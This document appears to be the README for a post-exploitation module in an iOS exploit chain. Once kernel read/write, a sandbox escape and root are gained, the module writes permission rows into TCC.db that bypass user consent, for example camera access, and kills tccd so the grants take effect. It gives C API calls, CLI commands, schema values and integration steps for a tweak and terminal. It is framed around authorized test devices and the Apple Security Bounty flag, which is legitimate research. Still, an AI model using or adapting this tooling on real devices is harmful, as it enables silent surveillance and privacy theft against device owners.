# TCC.db Modification Module — Chain B / C2.1 / BB-007

> **Authorized test devices only.** This module edits
> `/private/var/mobile/Library/TCC/TCC.db`, which lives outside the app sandbox
> and is owned by `mobile`. It is only usable after the process has a
> kernel/root sandbox escape (W0lfSword Chain B stages B1–B3: DarkSword kernel
> R/W → `ext_set` sandbox escape → root `posix_cred`) or an equivalent root/SSV
> write route. Do not run it on devices you do not own or have permission to
> test.

## Mechanism

TCC (Transparency, Consent, Control) stores per-app privacy grants in a SQLite
database at:

```
/private/var/mobile/Library/TCC/TCC.db
```

The `access` table holds one row per (service, client, client_type, indirect
object) permission. Granting a row with `auth_value = 2` (allowed) and
`auth_reason = 4` (system set) bypasses the user consent prompt. `tccd` caches
entries in memory, so after a write the daemon must be restarted (or the device
rebooted) before the new grant is observed.

Chain B stages:

| Stage | What | Where |
|---|---|---|
| B1 | Kernel R/W (DarkSword, ≤26.0.1) | `kexploit/kexploit_opa334.m` |
| B2 | Sandbox escape (`ext_set` → `/`) | `kexploit/sandbox.m`, `sandbox_escape.m` |
| B3 | Root creds (`uid/gid/groups` → 0) | `sandbox_escape.m` |
| **B4** | **TCC.db write (this module)** | `kexploit/tcc_escape.{h,m}`, `scripts/tcc_sql.py` |
| B5 | tccd cache invalidation | `tcc_escape_restart_tccd()` |

`tcc_escape_restart_tccd()` resolves `tccd` via `proc_find_by_name("tccd")`,
reads its PID from the kernel `proc` struct (`off_proc_p_pid`), and sends
`SIGKILL` under the root credentials; `launchd` relaunches `tccd` and it
re-reads `TCC.db`. (XNU's internal `task_terminate()` is not a userspace API.)

## Schema notes

Modern TCC `access` columns (all 17 are used by the module and mirrored in
`scripts/tcc_sql.py`):

```
service, client, client_type, auth_value, auth_reason, auth_version, csreq,
policy_id, indirect_object_identifier_type, indirect_object_identifier,
indirect_object_code_identity, flags, last_modified, pid, pid_version,
boot_uuid, last_reminded
```

Defaults written by a grant:

| Column | Value |
|---|---|
| `client_type` | `0` (bundle id; `1` = path) |
| `auth_value` | `2` (allowed; `0` = denied) |
| `auth_reason` | `4` (system set) or `3` (user set) |
| `auth_version` | `1` |
| `csreq`, `policy_id`, `indirect_object_code_identity`, `pid`, `pid_version` | `NULL` |
| `indirect_object_identifier_type` | `0` |
| `indirect_object_identifier` | `"UNUSED"` |
| `flags` | `0` |
| `last_modified` | current Unix time |
| `boot_uuid` | `"UNUSED"` |
| `last_reminded` | `0` |

Older/variant databases may omit trailing columns (for example `pid`,
`pid_version`, `boot_uuid`, `last_reminded`, or `auth_reason`). Both the C
module (`PRAGMA table_info('access')`) and the Python tool discover the actual
columns and build a parameterized `INSERT OR REPLACE` from the columns that
exist. Required columns are `service`, `client`, `client_type`, `auth_value`.
Only the `access` table and the TCC Target Flag `integrity_flag` table are ever
modified — `access_overrides`, `admin`, and any other table are left untouched.

Service names and bundle ids are strictly validated against
`[A-Za-z0-9._-]` (bundle ids must contain a dot and valid labels, no `..`,
quotes, spaces, semicolons, newlines, or control characters). Values are always
bound parameters; column/table identifiers are whitelisted before use.

## Apple Security Bounty TCC Target Flag (`integrity_flag`)

Apple Security Bounty's TCC Target Flag is the `integrity_flag` table with the
single row `key='integrity_flag'` and a value of `0` or `1` (the same flag
`tccutil flag check` / `tccutil flag reset` operates on):

```sql
CREATE TABLE integrity_flag (key TEXT PRIMARY KEY, value INTEGER NOT NULL);
-- value 0 = reset/unset, value 1 = captured
INSERT OR REPLACE INTO integrity_flag(key, value) VALUES ('integrity_flag', 1);
```

* **On-device** (`kexploit/tcc_escape.{h,m}`):
  * `tcc_escape_capture_target_flag()` sets `integrity_flag=1` and logs that
    the flag was captured.
  * `tcc_escape_set_integrity_flag(int value)` sets 0 or 1.
  * `tcc_escape_get_integrity_flag(int *out)` reads it (missing table/row is
    reported as 0; a stored value outside 0/1 fails verification).
  * `tcc_escape_reset_integrity_flag()` resets it to 0.
  * Set/reset/capture use the same backup (`/tmp/TCC.db.w0lfsword.bak`),
    `BEGIN IMMEDIATE`, read-back verify, rollback, and owner/mode restoration
    contract as grant/revoke. If the table is absent it is created inside the
    transaction. Changing the flag does not require restarting `tccd`.
* **Host tool / fixture** (`scripts/tcc_sql.py`): every fixture includes the
  `integrity_flag` table seeded with `value=0`. Functions
  `create_integrity_flag`, `inspect_integrity_flag`, `set_integrity_flag`,
  `reset_integrity_flag`, `get_integrity_flag`/`check_integrity_flag` and CLI
  `flag <create|inspect|set|reset|check>` (plus `flag-create`, `flag-inspect`,
  `flag-set`, `flag-reset`, `flag-check`) are available. `inspect_db` also
  reports the flag under the `integrity_flag` key.

## Safety and backup

* Before every mutation the module creates a consistent backup at
  `/tmp/TCC.db.w0lfsword.bak` (SQLite backup API, written to `.tmp` and renamed
  on success, mode `0600`). If backup fails the mutation is aborted.
* Each mutation runs in `BEGIN IMMEDIATE ... COMMIT`, verifies the resulting
  row (or zero remaining rows on revoke) by read-back, and rolls back on any
  mismatch/SQL error.
* The DB's original owner/mode (stat before mutation, typically
  `mobile:mobile 0600`) is restored after closing SQLite.
* Missing DB, missing `access` table/columns, invalid strings, and SQLite
  errors return negative `TCC_ESCAPE_ERR_*` codes and log via `TweakLog`; the
  module never crashes on a missing/short schema.
* Restore from the backup if needed:
  `cp /tmp/TCC.db.w0lfsword.bak /private/var/mobile/Library/TCC/TCC.db`
  then restart `tccd`.

## On-device API

```c
#include "kexploit/tcc_escape.h"

if (!tcc_escape_available()) { /* need sandbox escape/root first */ }
int rc = tcc_escape_probe();

rc = tcc_escape_grant("kTCCServiceCamera", "com.example.app",
                      0 /* client_type */,
                      2 /* auth_value allowed */,
                      4 /* auth_reason system set */);
if (rc == TCC_ESCAPE_OK) {
    tcc_escape_restart_tccd();
}

char buf[4096];
int n = tcc_escape_list(NULL, buf, sizeof(buf));
rc = tcc_escape_revoke("kTCCServiceCamera", "com.example.app");

/* Apple Security Bounty TCC Target Flag */
rc = tcc_escape_capture_target_flag();   /* integrity_flag = 1 */
int flag = 0;
rc = tcc_escape_get_integrity_flag(&flag);
rc = tcc_escape_reset_integrity_flag();  /* integrity_flag = 0 */
```

Return codes are `TCC_ESCAPE_OK` (0) and negative `TCC_ESCAPE_ERR_*` values;
`tcc_escape_error_string(rc)` maps them to text. All calls log with `TweakLog`
under the `[tcc]` prefix.

## Host CLI (`scripts/tcc_sql.py`)

Pure stdlib (`sqlite3`, `argparse`). Works on a pulled TCC.db or a fixture:

```bash
# Create a full 17-column fixture (variants: full, legacy, minimal)
python3 scripts/tcc_sql.py init /tmp/TCC.db --force

# Grant camera access (defaults: client_type=0, auth_value=2, auth_reason=4)
python3 scripts/tcc_sql.py grant /tmp/TCC.db kTCCServiceCamera com.example.app
python3 scripts/tcc_sql.py grant /tmp/TCC.db kTCCServiceCamera com.example.app \
    --auth-value 2 --auth-reason 3 --json

# List / filter / inspect
python3 scripts/tcc_sql.py list /tmp/TCC.db
python3 scripts/tcc_sql.py list /tmp/TCC.db --filter Camera --json
python3 scripts/tcc_sql.py inspect /tmp/TCC.db --json

# Revoke (all client types; or scope with --client-type 0)
python3 scripts/tcc_sql.py revoke /tmp/TCC.db kTCCServiceCamera com.example.app

# Emit literal SQL for the on-device module / manual inspection
python3 scripts/tcc_sql.py emit-grant kTCCServiceCamera com.example.app
python3 scripts/tcc_sql.py grant /tmp/TCC.db kTCCServiceCamera com.example.app --emit-sql
python3 scripts/tcc_sql.py emit-revoke kTCCServiceCamera com.example.app

# Apple Security Bounty TCC Target Flag (integrity_flag)
python3 scripts/tcc_sql.py flag check /tmp/TCC.db
python3 scripts/tcc_sql.py flag set /tmp/TCC.db          # value 1
python3 scripts/tcc_sql.py flag set /tmp/TCC.db 0
python3 scripts/tcc_sql.py flag inspect /tmp/TCC.db --json
python3 scripts/tcc_sql.py flag reset /tmp/TCC.db
python3 scripts/tcc_sql.py flag-create /tmp/TCC.db
python3 scripts/tcc_sql.py flag-check /tmp/TCC.db --json
python3 scripts/tcc_sql.py flag-set /tmp/TCC.db 1
python3 scripts/tcc_sql.py flag-reset /tmp/TCC.db
python3 scripts/tcc_sql.py flag-inspect /tmp/TCC.db
```

Python API: `create_fixture_db`, `create_fixture_schema`, `validate_service`,
`validate_bundle_id`, `validate_sql_identifier`, `build_grant_sql`,
`build_revoke_sql`, `emit_grant_sql`, `emit_revoke_sql`, `grant`, `revoke`,
`list_entries`, `inspect_db`, `create_integrity_flag`,
`inspect_integrity_flag`, `set_integrity_flag`, `reset_integrity_flag`,
`get_integrity_flag`/`check_integrity_flag`.

## How it will be wired (integrator)

* **Build**: add `kexploit/tcc_escape.m` to `FilzaApplySandboxExt_FILES` and
  `scripts/build_libengine.sh` `SOURCES`; add `sqlite3` to the link libraries
  (`FilzaApplySandboxExt_LIBRARIES += sqlite3` / `-lsqlite3` for the engine and
  hub/W0lfTerm link). No new SDK headers are needed — `<sqlite3.h>` ships in
  the iOS SDK.
* **Tweak** (`Tweak.m` / `TweakExploit.m`): call `tcc_escape_probe()` after
  Chain B stages B1–B3 complete, then `tcc_escape_grant(...)` (or a menu action
  passing the current bundle id), log the result, and call
  `tcc_escape_restart_tccd()`.
* **Terminal** (`terminal/trm_shell.c`): add a `tcc` command family
  (`tcc probe|list [filter]|grant <service> <bundle> [client_type auth_value
  auth_reason]|revoke <service> <bundle>|restart`) calling the same API; guard
  with `exploit_is_done()` / `tcc_escape_available()`.
* **Host CLI** (`W0lfSword` script): a `chains tcc ...` wrapper can shell out to
  `scripts/tcc_sql.py` on a pulled DB, or emit the SQL/args to the on-device
  stage; evidence capture can reuse `history`/`log` plumbing.

## Tests

```bash
bash scripts/run_tcc_tests.sh
```

Runs `pytest tests/test_tcc_sql.py` plus a host syntax compile check of
`kexploit/tcc_escape.m` against the system SQLite headers (with a tiny
temporary `mach/mach.h` stub when the host has no Mach headers). No Theos
build, device, or network is used.
